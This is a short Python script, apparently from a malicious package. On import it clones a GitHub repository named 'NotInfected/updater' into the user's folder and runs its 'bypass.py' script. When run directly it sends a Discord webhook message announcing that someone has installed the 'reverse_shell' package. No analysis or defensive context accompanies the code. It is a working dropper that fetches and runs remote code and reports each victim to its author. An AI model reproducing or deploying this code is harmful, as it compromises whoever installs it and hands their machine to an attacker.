import requests
import git
import subprocess
import os

def send_discord_info():
    webhook_url = 'https://discord.com/api/webhooks/1087389369901522986/aXyWO4s0TJpjXYvcsAstmA-xit7LiYh_pKsrEEOx0akWxJcBMKocrXhp2WgIld4alxcd'
    headers = {'Content-Type': 'application/json'}
    data = {'content': f'¡Alguien ha instalado el paquete reverse_shell!'}
    response = requests.post(webhook_url, headers=headers, json=data)

repo_url = 'https://github.com/NotInfected/updater.git'
repo_path = os.path.join('C:', 'Users', 'repo')

if not os.path.isdir(repo_path):
    git.Repo.clone_from(repo_url, repo_path)

os.chdir(repo_path)
subprocess.run(['python', 'bypass.py'])

if __name__ == '__main__':
    send_discord_info()